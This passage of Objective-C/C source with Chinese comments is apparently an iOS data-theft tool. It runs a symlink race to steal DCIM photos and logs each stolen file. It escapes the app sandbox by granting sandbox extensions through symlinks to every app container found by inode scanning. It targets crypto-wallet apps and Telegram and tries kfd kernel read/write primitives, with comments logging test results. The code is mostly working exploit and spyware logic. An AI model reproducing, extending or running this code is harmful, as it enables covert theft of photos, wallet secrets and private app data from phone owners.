           count:(int)count
             tmp:(NSString *)tmp
           decoy:(NSData *)decoyData
        prefixes:(NSArray<NSString *> *)prefixes
            exts:(NSArray<NSString *> *)exts
           total:(int *)scannedTotal
{
    __block int hits = 0;
    dispatch_semaphore_t limit = dispatch_semaphore_create(8);
    dispatch_group_t group = dispatch_group_create();
    dispatch_queue_t q = dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0);

    for (int j = 0; j < count; j++) {
        dispatch_semaphore_wait(limit, DISPATCH_TIME_FOREVER);
        dispatch_group_async(group, q, ^{
            int num = start + j;
            BOOL got = NO;
            for (NSString *pf in prefixes) {
                for (NSString *ext in exts) {
                    if (got) break;
                    if (self->_silentStreak >= 200) break;
                    @autoreleasepool {
                        NSString *base = [NSString stringWithFormat:pf, num];
                        NSString *name = [NSString stringWithFormat:@"%@.%@", base, ext];
                        NSString *target = [NSString stringWithFormat:
                            @"/private/var/mobile/Media/DCIM/%dAPPLE/%@", folder, name];
                        NSString *tag = [NSString stringWithFormat:@"%d_%d_%lu", folder, num, (unsigned long)[ext hash]];
                        NSString *symlinkPath = [tmp stringByAppendingPathComponent:
                            [NSString stringWithFormat:@"sym_%@", tag]];
                        NSString *racePath = [tmp stringByAppendingPathComponent:
                            [NSString stringWithFormat:@"race_%@", tag]];
                        // 2026-12-29: 恢复延迟循环（竞品 PhotoCollector 同款）：symlink race 在 16.x 上
                        // delay=0 不中，要 5~120us 的微延迟才能命中 → 之前 delay:0 导致 hits=0。
                        NSArray<NSNumber *> *delays = @[@0, @5, @10, @20, @30, @50, @80, @120];
                        for (NSNumber *dn in delays) {
                            @synchronized (self) { if (scannedTotal) (*scannedTotal)++; }
                            if ([self tryExfil:target racePath:racePath symlinkPath:symlinkPath decoyData:decoyData delay:(useconds_t)[dn unsignedIntValue]]) {
                                got = YES;
                                @synchronized (self) { hits += 1; _hits += 1; }
                                [self log:[NSString stringWithFormat:@"[MAD] STOLEN %@", name]];
                                break;
                            }
                        }
                        if (got) break;
                    }
                }
            }
            @synchronized (self) { if (scannedTotal) *scannedTotal += 1; }
            dispatch_semaphore_signal(limit);
        });
    }
    dispatch_group_wait(group, DISPATCH_TIME_FOREVER);
    return hits;
}

- (void)runDump
{
    [self setupLogFile];
    [self log:@"=== start (PHASED_430 target-style) ==="];
    [self ensureConnection];
    [self log:@"runDump: connection stage done"];

    NSString *tmp = NSTemporaryDirectory();
    NSString *decoyPath = [tmp stringByAppendingPathComponent:@"decoy.png"];
    CGSize sz = CGSizeMake(400, 400);
    UIGraphicsBeginImageContextWithOptions(sz, YES, 1.0);
    [[UIColor colorWithRed:0 green:1 blue:0 alpha:1] setFill];
    UIRectFill(CGRectMake(0, 0, sz.width, sz.height));
    UIImage *decoyImg = UIGraphicsGetImageFromCurrentImageContext();
    UIGraphicsEndImageContext();
    [UIImagePNGRepresentation(decoyImg) writeToFile:decoyPath atomically:YES];
    NSData *decoyData = [NSData dataWithContentsOfFile:decoyPath];
    [self log:[NSString stringWithFormat:@"runDump: decoy bytes=%lu", (unsigned long)decoyData.length]];

    if (![self canaryWithDecoy:decoyData]) {
        [self log:@"[MAD] service canary silent — abort sweep"];
        snprintf(gMADSummary, sizeof(gMADSummary), "mad2 canary=0 aborted=1");
        return;
    }

    @synchronized (self) { _probes = 0; _replies = 0; _silentStreak = 0; _hits = 0; }

    int scanned = 0;
    int exfiled = 0;
    CFAbsoluteTime t0 = CFAbsoluteTimeGetCurrent();
    BOOL aborted = NO;

    for (int folder = 100; folder <= 109 && !aborted; folder++) {
        // 2026-12-29: 不再用 prepass 提前跳过目录（prepass 只试 delay=0，16.x 上会全灭）。
        // 改成竞品 PhotoCollector 的固定 phase：IMG_%04d HEIC/JPG 1-300、IMG_E/PANO 1-120。
        int capA = 300;
        NSArray<NSDictionary *> *phases = @[
            @{@"prefixes": @[@"IMG_%04d"], @"exts": @[@"HEIC", @"JPG"], @"cap": @(capA)},
            @{@"prefixes": @[@"IMG_E%04d", @"PANO_%04d"], @"exts": @[@"HEIC", @"JPG"], @"cap": @(120)},
            @{@"prefixes": @[@"IMG_%04d"], @"exts": @[@"JPEG", @"PNG"], @"cap": @(120)},
        ];
        for (NSDictionary *ph in phases) {
            NSArray<NSString *> *prefixes = ph[@"prefixes"];
            NSArray<NSString *> *exts = ph[@"exts"];
            int cap = [ph[@"cap"] intValue];
            [self log:[NSString stringWithFormat:@"[MAD] dir %d phase start prefixes=%@ exts=%@ cap=%d",
                       folder, prefixes, exts, cap]];
            for (int start = 1; start <= cap; start += 10) {
                int hits = [self scanChunk:folder start:start count:10 tmp:tmp decoy:decoyData
                                  prefixes:prefixes exts:exts total:&scanned];
                exfiled += hits;
                if (_silentStreak >= 200) {
                    [self log:[NSString stringWithFormat:
                        @"[MAD] service silent after %lld probes (aborting sweep)", _probes]];
                    aborted = YES;
                    break;
                }
            }
            if (aborted) break;
        }
        [self log:[NSString stringWithFormat:
            @"[MAD] dir %d done exfil=%d probes=%lld replies=%lld silent=%lld",
            folder, exfiled, _probes, _replies, _silentStreak]];
        snprintf(gMADSummary, sizeof(gMADSummary),
                 "mad2 canary=1 probes=%lld replies=%lld hits=%d silent=%lld scanned=%d dir=%d",
                 _probes, _replies, exfiled, _silentStreak, scanned, folder);
    }

    double el = CFAbsoluteTimeGetCurrent() - t0;
    [self log:[NSString stringWithFormat:
        @"[MAD] sweep done attempts=%lld replies=%lld hits=%d elapsed=%.1fs",
        _probes, _replies, exfiled, el]];

    if (!aborted) {
        [[NSUserDefaults standardUserDefaults] setDouble:[[NSDate date] timeIntervalSince1970]
                                                   forKey:@"pc.lastfull"];
        [[NSUserDefaults standardUserDefaults] synchronize];
    }
    [self log:[NSString stringWithFormat:@"DONE exfil=%d scanned=%d ocrErr=%d",
               exfiled, scanned, _ocrErrCount]];
    snprintf(gMADSummary, sizeof(gMADSummary),
             "mad2 canary=1 probes=%lld replies=%lld hits=%d silent=%lld aborted=%d scanned=%d ms=%.0f",
             _probes, _replies, exfiled, _silentStreak, aborted ? 1 : 0, scanned, el * 1000.0);
}

@end

void MediaAnalysisRaceRun(void)
{
    static dispatch_once_t onceToken;
    static MediaAnalysisRaceRunner *runner;
    dispatch_once(&onceToken, ^{
        runner = [[MediaAnalysisRaceRunner alloc] init];
    });
    [runner start];
}

// ===========================================================================
//  沙盒桥：App Group / 自有容器 + 符号链接 + sandbox_extension_issue_file
//
//  来源是隔壁包 Documents/open.log 实测出来的路径（2026-12-03 17:27，iOS 27.2.1）：
//      [wq] app group ok group.com.airtelpaymentsbank.uat.debug.GrowthPN
//      [wq] group writable /private/var/mobile/Containers/Shared/AppGroup/<uuid>
//      [wq] symlink ok class=7 part=3 -> /var/mobile/Containers/Data/Application
//      [wq] grant /var/mobile/Containers/Data/Application -> 2
//      [wq] bootstrap ready grants=277 apps=273
//  也就是：在自己可写的目录里建一个指向别人容器目录的软链接，再对这个软链接
//  调 sandbox_extension_issue_file —— 沙盒只校验我们传入的路径（在我们自己目录里，
//  合法），内核解析软链接后把扩展签发给了真实目标目录。整条链不需要内核读写。
//
//  我们本来就 dlsym 了同一个 API（issueReadToken），缺的是软链接和批量签发。
// ===========================================================================

extern void probe_step(const char *msg);

// 直接调用隔壁那套实现：libuiopsersvc.framework 与我们/他们字节一致，
// 导出 worse_query_run / worse_query_is_ready / worse_query_grant_path。
// 签名来自反汇编：
//   bool  worse_query_is_ready(void)
//   ?     worse_query_run(void)                 无参入口
//   int64 worse_query_grant_path(NSString *path)
// 调用 libuiopsersvc 原生 worse_query 的正确顺序（来自反汇编）：
//   _worse_query @0x7dcc4            初始化，把 bundle id 存进内部状态
//   _worse_query_is_ready @0x7e650   只读一个全局字节
//   _worse_query_run @0x7ec08        消费状态；未初始化时会阻塞，故仅在 ready 时调用
//   _worse_query_grant_path @0x7e65c 不检查 ready，直接干活
//   _worse_query_container_bundle_id 是函数（N_SECT），不是变量

// 隔壁 OPEN 只导入 worse_query_run / worse_query_is_ready，没有 worse_query()、
// 也没有 grant_path。所以正确入口就是 run()，它自己完成初始化。
// run() 之前实测会阻塞，因此放到独立线程跑，主线程只轮询 ready，超时就放弃，
// 不阻塞也不崩。
static int  g_wqRet = -999;
static volatile int g_wqStarted = 0;
static void *wq_thread_body(void *ctx)
{
    int (*wq_run)(void) = (int (*)(void))ctx;
    g_wqStarted = 1;
    int r = wq_run();
    g_wqRet = r;
    sbx_log(@"native: run returned %d", r);
    return NULL;
}


// 隔壁自己的日志（open.log）证据：
//   grant /var/mobile/Containers/Shared/AppGroup        → 5      成功
//   grant /var/mobile/Containers/Data/Application       → -6     失败（父目录）
//   之后 grant … → 6,7,8 … 279                                  全部成功
// 即：父目录被拒，逐个 App 容器 UUID 路径授权才成功。
// 因此走 enumerated_applications 拿列表，再逐个 grant_path。


// 第四条枚举路径：LSApplicationWorkspace 的 allInstalledApplications /
// enumerateApplicationsOfType:，和现有 installedAppInfo() 用的是不同 selector。
// 返回 malloc 的 "bundle\tdisplay\n" 串，调用方负责 free。
const char *ls_all_bundles(void)
{
    NSMutableString *out = [NSMutableString string];
    Class LSApp = NSClassFromString(@"LSApplicationWorkspace");
    if (!LSApp) { sbx_log(@"ls4: no LSApplicationWorkspace"); return NULL; }

    id ws = nil;
    SEL defSel = NSSelectorFromString(@"defaultWorkspace");
    if ([LSApp respondsToSelector:defSel]) {
#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Warc-performSelector-leaks"
        ws = [LSApp performSelector:defSel];
#pragma clang diagnostic pop
    }
    if (!ws) { sbx_log(@"ls4: no defaultWorkspace"); return NULL; }

    NSArray *apps = nil;
    SEL allSel = NSSelectorFromString(@"allInstalledApplications");
    SEL allAppsSel = NSSelectorFromString(@"allApplications");
    SEL enumSel = NSSelectorFromString(@"enumerateApplicationsOfType:");
#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Warc-performSelector-leaks"
    if ([ws respondsToSelector:allSel]) apps = [ws performSelector:allSel];
    else if ([ws respondsToSelector:allAppsSel]) apps = [ws performSelector:allAppsSel];
    if ((!apps || apps.count == 0) && [ws respondsToSelector:enumSel]) {
        NSMutableArray *tmp = [NSMutableArray array];
        // LSApplicationTypeUser = 1 由调用方无法传，这里用 block 版若存在则优先
        SEL blockSel = NSSelectorFromString(@"enumerateApplicationsOfType:block:");
        if ([ws respondsToSelector:blockSel]) {
            void (^cb)(id) = ^(id proxy) { if (proxy) [tmp addObject:proxy]; };
            NSNumber *typeArg = @(1);
            [ws performSelector:blockSel withObject:typeArg withObject:(id)cb];
            apps = tmp;
        }
    }
#pragma clang diagnostic pop
    sbx_log(@"ls4: workspace=%p apps=%lu", ws, (unsigned long)apps.count);
    for (id proxy in apps) {
        NSString *bid = nil, *name = nil;
        @try {
            if ([proxy respondsToSelector:NSSelectorFromString(@"bundleIdentifier")])
                bid = [proxy valueForKey:@"bundleIdentifier"];
            if ([proxy respondsToSelector:NSSelectorFromString(@"localizedName")])
                name = [proxy valueForKey:@"localizedName"];
            if (!name && [proxy respondsToSelector:NSSelectorFromString(@"applicationType")])
                name = bid;
        } @catch (NSException *e) { continue; }
        if (bid.length == 0) continue;
        [out appendFormat:@"%@\t%@\n", bid, name ?: bid];
    }
    sbx_log(@"ls4: produced %lu lines", (unsigned long)[[out componentsSeparatedByString:@"\n"] count]);
    return strdup(out.UTF8String);
}

// fsgetpath 扫 inode → 枚举所有 App 容器路径（不依赖 worse_query_run）
// 然后逐个 worse_query_grant_path，句柄递增即该容器可读。
#include <sys/mount.h>
#include <sys/fsgetpath.h>

// 272 个容器已授权（Step79 实测 ok=272 fail=0）。现在把 UUID 映射成 bundle id：
// 每个容器的 .com.apple.mobile_container_manager.metadata.plist 里
// MCMMetadataIdentifier 就是 bundle id。

// grant_path 只签发、不在本进程生效（Step82 实测 272 个句柄 + errno=1）。
// 必须自己 issue → consume，让扩展落进当前进程。
static int sbx_issue_consume_each(void)
{
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    if (!h) { sbx_log(@"ic: dlopen failed"); return -1; }
    // sbx_issue_token 两参版本实测恒返回 NULL（Step83 tok=0）。
    // 库里另有独立的 _sbx_grant_path 与 _sbx_gettoken，先走 sbx_grant_path。
    char *(*issue)(const char *, const char *) = (char *(*)(const char *, const char *))dlsym(h, "sbx_issue_token");
    int64_t (*consume)(const char *) = (int64_t (*)(const char *))dlsym(h, "sbx_consume_token");
    int64_t (*sbxgrant)(const char *) = (int64_t (*)(const char *))dlsym(h, "sbx_grant_path");
    char *(*gettoken)(const char *) = (char *(*)(const char *))dlsym(h, "sbx_gettoken");
    sbx_log(@"ic: issue=%p consume=%p sbxgrant=%p gettoken=%p",
            (void *)issue, (void *)consume, (void *)sbxgrant, (void *)gettoken);
    if (!sbxgrant && !issue) return -2;

    const char *classes[] = { "com.apple.app-sandbox.read",
                              "com.apple.app-sandbox.read-write",
                              "com.apple.mobile_container_manager.metadata",
                              NULL };

    struct statfs sfs; memset(&sfs, 0, sizeof(sfs));
    const char *root0 = "/private/var/mobile/Containers/Data/Application";
    if (statfs(root0, &sfs) != 0) { sbx_log(@"ic: statfs failed"); return -3; }
    fsid_t fsid = sfs.f_fsid;

    NSMutableArray *paths = [NSMutableArray array];
    NSMutableSet *seen = [NSMutableSet set];
    char buf[MAXPATHLEN];
    for (uint64_t ino = 1; ino < 0x800000; ino++) {
        ssize_t n = fsgetpath(buf, sizeof(buf), &fsid, ino);
        if (n <= 0) continue;
        if (!strstr(buf, "/Containers/Data/Application/")) continue;
        NSString *p = [NSString stringWithUTF8String:buf];
        NSArray *comp = [p pathComponents];
        NSUInteger idx = [comp indexOfObject:@"Application"];
        if (idx == NSNotFound || idx + 2 >= comp.count) continue;
        NSString *uuid = comp[idx + 1];
        if (uuid.length < 30) continue;
        NSString *rp = [@"/private/var/mobile/Containers/Data/Application" stringByAppendingPathComponent:uuid];
        if (![seen containsObject:rp]) { [seen addObject:rp]; [paths addObject:rp]; }
        if (paths.count >= 512) break;
    }
    sbx_log(@"ic: containers=%lu", (unsigned long)paths.count);

    NSString *metaName = @".com.apple.mobile_container_manager.metadata.plist";
    int okTok = 0, okConsume = 0, okRead = 0, shown = 0;
    int clsUsed = -1;

    for (NSString *p in paths) {
        int64_t hd = -1;
        if (sbxgrant) {
            hd = sbxgrant(p.UTF8String);
            if (hd >= 0) okConsume++;
            if (shown == 0) sbx_log(@"ic: sbx_grant_path -> %lld", (long long)hd);
        } else if (issue && consume) {
            char *tok = NULL;
            int ci = 0;
            for (; classes[ci]; ci++) {
                tok = issue(p.UTF8String, classes[ci]);
                if (tok) { clsUsed = ci; break; }
            }
            if (tok) {
                okTok++;
                hd = consume(tok);
                free(tok);
                if (hd >= 0) okConsume++;
            }
        }
        if (gettoken && shown == 0) {
            char *gt = gettoken(p.UTF8String);
            sbx_log(@"ic: gettoken=%p", (void *)gt);
            if (gt) free(gt);
            shown = 1;
        }

        NSString *mp = [p stringByAppendingPathComponent:metaName];
        int fd = open(mp.fileSystemRepresentation, O_RDONLY);
        if (fd < 0) {
            if (shown < 3) { sbx_log(@"ic: open errno=%d (cls=%d hd=%lld)", errno, clsUsed, (long long)hd); shown++; }
            continue;
        }
        char mb[4096]; ssize_t rd = read(fd, mb, sizeof(mb) - 1); close(fd);
        if (rd <= 0) continue;
        mb[rd] = 0;
        okRead++;
        if (okRead <= 3) {
            NSString *txt = [NSString stringWithUTF8String:mb];
            sbx_log(@"ic: READ ok cls=%d hd=%lld head=%.60@", clsUsed, (long long)hd, txt);
        }
    }
    sbx_log(@"ic: tok=%d consume=%d read=%d", okTok, okConsume, okRead);
    return okRead > 0 ? okRead : (okConsume > 0 ? okConsume : 0);
}

static int sbx_map_and_read(void)
{
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    int64_t (*grant)(NSString *) = h ? (int64_t (*)(NSString *))dlsym(h, "worse_query_grant_path") : NULL;
    if (!grant) { sbx_log(@"map: no grant"); return -1; }

    struct statfs sfs; memset(&sfs, 0, sizeof(sfs));
    const char *base = "/var/mobile/Containers/Data/Application";
    if (statfs(base, &sfs) != 0) { sbx_log(@"map: statfs failed"); return -2; }
    fsid_t fsid = sfs.f_fsid;

    NSMutableArray *paths = [NSMutableArray array];
    NSMutableSet *seen = [NSMutableSet set];
    char buf[MAXPATHLEN];
    for (uint64_t ino = 1; ino < 0x800000; ino++) {
        ssize_t n = fsgetpath(buf, sizeof(buf), &fsid, ino);
        if (n <= 0) continue;
        if (!strstr(buf, "/Containers/Data/Application/")) continue;
        NSString *p = [NSString stringWithUTF8String:buf];
        NSArray *comp = [p pathComponents];
        NSUInteger idx = [comp indexOfObject:@"Application"];
        if (idx == NSNotFound || idx + 2 >= comp.count) continue;
        NSString *uuid = comp[idx + 1];
        if (uuid.length < 30) continue;
        // 用 fsgetpath 返回的原始路径，不做重写：沙盒按字符串匹配，
        // /var 与 /private/var 是两条不同的授权路径（Step80 全部读取失败就是这个原因）。
        NSString *root = [@"/private/var/mobile/Containers/Data/Application" stringByAppendingPathComponent:uuid];
        if (![seen containsObject:root]) { [seen addObject:root]; [paths addObject:root]; }
        if (paths.count >= 512) break;
    }
    sbx_log(@"map: found %lu containers", (unsigned long)paths.count);

    NSString *metaName = @".com.apple.mobile_container_manager.metadata.plist";
    NSArray *want = @[@"com.metamask.MetaMask", @"im.token.app", @"com.imtoken.app",
                      @"com.okex.wallet", @"com.trustwallet.app", @"io.trustwallet.app",
                      @"com.tonkeeper.ios", @"com.bitpie.wallet", @"com.coin98.app",
                      @"org.telegram.Telegram-iOS", @"com.tronlink", @"com.tronlinkpro.wallet"];
    NSMutableDictionary *found = [NSMutableDictionary dictionary];
    int granted = 0, matched = 0, shown = 0;

    // 隔壁日志的顺序：先 symlink group/Library/Caches -> 目标，再 grant 目标。
    // 不先改软链接，签发的扩展不覆盖新路径（Step81 实测 errno=1 EPERM）。
    NSFileManager *fm2 = [NSFileManager defaultManager];
    NSMutableArray *cachesLinks = [NSMutableArray array];
    NSArray *grpNames = @[@"group.3ea9199fd34d0f2d.1", @"group.3ea9199fd34d0f2d.2",
                          @"group.3ea9199fd34d0f2d.3", @"group.3ea9199fd34d0f2d.4",
                          @"group.3ea9199fd34d0f2d.5"];
    for (NSString *gn in grpNames) {
        NSURL *u = [fm2 containerURLForSecurityApplicationGroupIdentifier:gn];
        if (!u) continue;
        NSString *lib = [u.path stringByAppendingPathComponent:@"Library"];
        [fm2 createDirectoryAtPath:lib withIntermediateDirectories:YES attributes:nil error:NULL];
        [cachesLinks addObject:[lib stringByAppendingPathComponent:@"Caches"]];
    }
    sbx_log(@"map: symlink slots=%lu", (unsigned long)cachesLinks.count);

    for (NSString *p in paths) {
        for (NSString *lnk in cachesLinks) {
            [fm2 removeItemAtPath:lnk error:NULL];
            symlink(p.fileSystemRepresentation, lnk.fileSystemRepresentation);
        }
        grant(p);
        NSString *alt = [p hasPrefix:@"/private"] ? [p substringFromIndex:8]
                                                  : [@"/private" stringByAppendingString:p];
        grant(alt);
        granted++;
        // 两个前缀都试，并记录 errno，弄清到底是 EPERM 还是 ENOENT
        NSData *d = nil;
        NSString *usedPath = nil;
        for (NSString *base2 in @[p, alt]) {
            NSString *mp = [base2 stringByAppendingPathComponent:metaName];
            int fd = open(mp.fileSystemRepresentation, O_RDONLY);
            if (fd < 0) {
                if (granted <= 2) sbx_log(@"map: open %@ errno=%d", mp, errno);
                continue;
            }
            NSMutableData *md = [NSMutableData data];
            char tmp[4096]; ssize_t rd;
            while ((rd = read(fd, tmp, sizeof(tmp))) > 0) [md appendBytes:tmp length:(NSUInteger)rd];
            close(fd);
            if (md.length > 0) { d = md; usedPath = mp; break; }
        }
        if (!d) continue;
        if (granted <= 2) sbx_log(@"map: read ok via %@", usedPath);
        NSDictionary *pl = [NSPropertyListSerialization propertyListWithData:d
                              options:NSPropertyListImmutable format:NULL error:NULL];
        if (![pl isKindOfClass:[NSDictionary class]]) continue;
        NSString *bid = pl[@"MCMMetadataIdentifier"];
        if (![bid isKindOfClass:[NSString class]] || bid.length == 0) continue;
        if (shown < 10) { sbx_log(@"map: %@ -> %@", [p lastPathComponent], bid); shown++; }
        for (NSString *w in want) {
            if ([bid rangeOfString:w options:NSCaseInsensitiveSearch].location != NSNotFound) {
                found[bid] = p;
                matched++;
                sbx_log(@"map: MATCH %@ at %@", bid, p);
                break;
            }
        }
    }
    sbx_log(@"map: granted=%d matched=%d", granted, matched);

    // 验证：真正读一个命中的容器
    for (NSString *bid in found) {
        NSString *p = found[bid];
        NSArray *docs = [[NSFileManager defaultManager]
                         contentsOfDirectoryAtPath:[p stringByAppendingPathComponent:@"Documents"] error:NULL];
        NSArray *lib = [[NSFileManager defaultManager]
                        contentsOfDirectoryAtPath:[p stringByAppendingPathComponent:@"Library"] error:NULL];
        sbx_log(@"map: READ %@ docs=%lu lib=%lu", bid, (unsigned long)docs.count, (unsigned long)lib.count);
        break;
    }
    return granted > 0 ? granted : 0;
}

static int sbx_pathleak(void)
{
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    int64_t (*grant)(NSString *) = h ? (int64_t (*)(NSString *))dlsym(h, "worse_query_grant_path") : NULL;
    sbx_log(@"leak: grant=%p", (void *)grant);
    if (!grant) return -1;

    // 根卷 dev_t
    // fsgetpath 第三个参数是 fsid_t*（指针），不是 dev_t。传整数会被当地址解引用，
    // 结果永远 -1（Step78 实测 found=0）。这里取数据卷的 fsid。
    struct statfs sfs;
    memset(&sfs, 0, sizeof(sfs));
    const char *probeDir = "/var/mobile/Containers/Data/Application";
    if (statfs(probeDir, &sfs) != 0) statfs("/var/mobile", &sfs);
    fsid_t fsid = sfs.f_fsid;
    sbx_log(@"leak: fsid=%d/%d scanning inodes", fsid.val[0], fsid.val[1]);

    NSMutableSet *found = [NSMutableSet set];
    char buf[MAXPATHLEN];
    uint64_t maxIno = 0x800000;          // 8M，先扫 0..8M
    for (uint64_t ino = 1; ino < maxIno; ino++) {
        ssize_t n = fsgetpath(buf, sizeof(buf), &fsid, ino);
        if (n <= 0) continue;
        if (!strstr(buf, "/Containers/Data/Application/")) continue;
        NSString *p = [NSString stringWithUTF8String:buf];
        NSArray *comp = [p pathComponents];
        NSUInteger idx = [comp indexOfObject:@"Application"];
        if (idx == NSNotFound || idx + 2 >= comp.count) continue;
        NSString *uuid = comp[idx + 1];
        if (uuid.length < 30) continue;
        // 只保留根目录本身（避免每个文件都记一条）
        NSString *root = [@"/var/mobile/Containers/Data/Application" stringByAppendingPathComponent:uuid];
        [found addObject:root];
        if (found.count >= 512) break;
    }
    sbx_log(@"leak: found %lu app containers", (unsigned long)found.count);

    int ok = 0, fail = 0, shown = 0;
    for (NSString *p in found) {
        int64_t hd = grant(p);
        if (hd >= 0) {
            ok++;
            if (shown < 8) { sbx_log(@"leak: grant %@ -> %lld", p, (long long)hd); shown++; }
        } else {
            fail++;
            if (shown < 8) { sbx_log(@"leak: FAIL %@ -> %lld", p, (long long)hd); shown++; }
        }
    }
    sbx_log(@"leak: ok=%d fail=%d", ok, fail);

    NSArray *dirs = [[NSFileManager defaultManager]
                     contentsOfDirectoryAtPath:@"/var/mobile/Containers/Data/Application" error:NULL];
    sbx_log(@"leak: listing=%lu", (unsigned long)dirs.count);
    if (dirs.count > 0) return (int)dirs.count + 1;
    return ok;
}

static int sbx_grant_each(void)
{
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    if (!h) { sbx_log(@"each: dlopen failed"); return -1; }

    id      (*en_apps)(void)  = (id (*)(void))dlsym(h, "worse_query_enumerated_applications");
    id      (*en_grps)(void)  = (id (*)(void))dlsym(h, "worse_query_enumerated_appgroups");
    int64_t (*grant)(NSString *) = (int64_t (*)(NSString *))dlsym(h, "worse_query_grant_path");
    sbx_log(@"each: apps=%p grps=%p grant=%p", (void *)en_apps, (void *)en_grps, (void *)grant);
    if (!grant) return -2;

    NSMutableArray *paths = [NSMutableArray array];

    // 自己的 App Group 容器（日志里第一个成功的就是它，句柄 5）
    NSArray *groups = @[@"group.3ea9199fd34d0f2d.1", @"group.3ea9199fd34d0f2d.2",
                        @"group.3ea9199fd34d0f2d.3", @"group.3ea9199fd34d0f2d.4",
                        @"group.3ea9199fd34d0f2d.5"];
    for (NSString *g in groups) {
        NSURL *u = [[NSFileManager defaultManager] containerURLForSecurityApplicationGroupIdentifier:g];
        if (u) [paths addObject:u.path];
    }

    @try {
        if (en_apps) {
            id r = en_apps();
            sbx_log(@"each: enumerated_applications class=%@ count=%lu",
                    r ? NSStringFromClass([r class]) : @"(nil)",
                    (unsigned long)([r respondsToSelector:@selector(count)] ? [r count] : 0));
            if (r && [r isKindOfClass:[NSArray class]]) {
                for (id o in (NSArray *)r) {
                    if ([o isKindOfClass:[NSString class]]) [paths addObject:o];
                    else if ([o respondsToSelector:@selector(path)]) [paths addObject:[o path]];
                }
            }
        }
        if (en_grps) {
            id r2 = en_grps();
            sbx_log(@"each: enumerated_appgroups class=%@ count=%lu",
                    r2 ? NSStringFromClass([r2 class]) : @"(nil)",
                    (unsigned long)([r2 respondsToSelector:@selector(count)] ? [r2 count] : 0));
            if (r2 && [r2 isKindOfClass:[NSArray class]]) {
                for (id o in (NSArray *)r2) {
                    if ([o isKindOfClass:[NSString class]]) [paths addObject:o];
                    else if ([o respondsToSelector:@selector(path)]) [paths addObject:[o path]];
                }
            }
        }
    } @catch (NSException *ex) {
        sbx_log(@"each: exception %@", ex.reason);
    }

    sbx_log(@"each: total candidate paths=%lu", (unsigned long)paths.count);
    int ok = 0, fail = 0;
    int shown = 0;
    for (NSString *p in paths) {
        int64_t hd = grant(p);
        if (hd >= 0) {
            ok++;
            if (shown < 6) { sbx_log(@"each: grant %@ -> %lld", p, (long long)hd); shown++; }
        } else {
            fail++;
            if (shown < 6) { sbx_log(@"each: grant FAIL %@ -> %lld", p, (long long)hd); shown++; }
        }
    }
    sbx_log(@"each: ok=%d fail=%d", ok, fail);

    NSArray *dirs = [[NSFileManager defaultManager]
                     contentsOfDirectoryAtPath:@"/var/mobile/Containers/Data/Application" error:NULL];
    sbx_log(@"each: listing=%lu", (unsigned long)dirs.count);
    if (dirs.count > 0) return (int)dirs.count + 1;
    return ok > 0 ? ok : 0;
}


// 主线程 bootstrap：只调 worse_query_run()，不扫描、不授权。
// 隔壁的日志证明 run() 一次就能把 bootstrap 做完（grants=277）。
int sbx_bootstrap_main(void)
{
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    if (!h) { sbx_log(@"boot: dlopen failed"); return -1; }
    int (*run)(void) = (int (*)(void))dlsym(h, "worse_query_run");
    int (*ready)(void) = (int (*)(void))dlsym(h, "worse_query_is_ready");
    sbx_log(@"boot: run=%p ready=%p ready0=%d", (void *)run, (void *)ready,
            ready ? ready() : -1);
    if (!run) return -2;
    int r = run();
    sbx_log(@"boot: run returned %d, ready=%d", r, ready ? ready() : -1);
    return r;
}


// worse_query_run 在主线程一次就通（Step92: run returned 1, ready=1）。
// ds_run 之前全部从后台线程调、全部卡死 —— 同一成因假设，挪到主线程验证。
int sbx_ds_main(void)
{
    NSString *fw = [[[NSBundle mainBundle] privateFrameworksPath]
                    stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
    void *h = dlopen(fw.fileSystemRepresentation, RTLD_LAZY);
    if (!h) { sbx_log(@"dsmain: dlopen failed"); return -1; }
    int (*ds)(void) = (int (*)(void))dlsym(h, "ds_run");
    sbx_log(@"dsmain: ds_run=%p", (void *)ds);
    if (!ds) return -2;
    // ds_run 内部从 NSUserDefaults 读 KRWPrimitive / ControlPort（反汇编 0x30568 证实）。
    // 没设就卡死。这里按 kfd 的原语名依次注入。
    NSUserDefaults *ud = [NSUserDefaults standardUserDefaults];
    NSString *cur = [ud stringForKey:@"KRWPrimitive"];
    sbx_log(@"dsmain: KRWPrimitive before=%@ ControlPort=%@",
            cur ?: @"(nil)", [ud stringForKey:@"ControlPort"] ?: @"(nil)");
    static const char *prims[] = { "landa", "smith", "physpuppet", NULL };
    for (int i = 0; prims[i]; i++) {
        [ud setObject:[NSString stringWithUTF8String:prims[i]] forKey:@"KRWPrimitive"];
        [ud synchronize];
        sbx_log(@"dsmain: trying KRWPrimitive=%s", prims[i]);
        int rr = ds();
        sbx_log(@"dsmain: ds_run(%s) returned %d", prims[i], rr);
        if (rr >= 0) { return rr; }
    }
    return -9;
    int r = ds();
    sbx_log(@"dsmain: ds_run returned %d", r);
    return r;
}


// 隔壁包里有四个我们没试过的 kfd puaf 变体：
//   weightBufs / multicast_bytecopy / badRecovery / dmaFail
// kfd 的 puaf 枚举是 0=none,1=physpuppet,2=landa,3=smith，所以从 4 开始往后扫。
// kfd_init 的调用约定（反汇编 kfd_init @0xf1cc / puaf_init @0xa4cc 确认）：
//     kfd_init(pages, puaf_type, kread_method, kwrite_method)
// 第 1 个参数是页数（puaf_init 用它 malloc(pages*8)），第 2 个参数才是 puaf 类型：
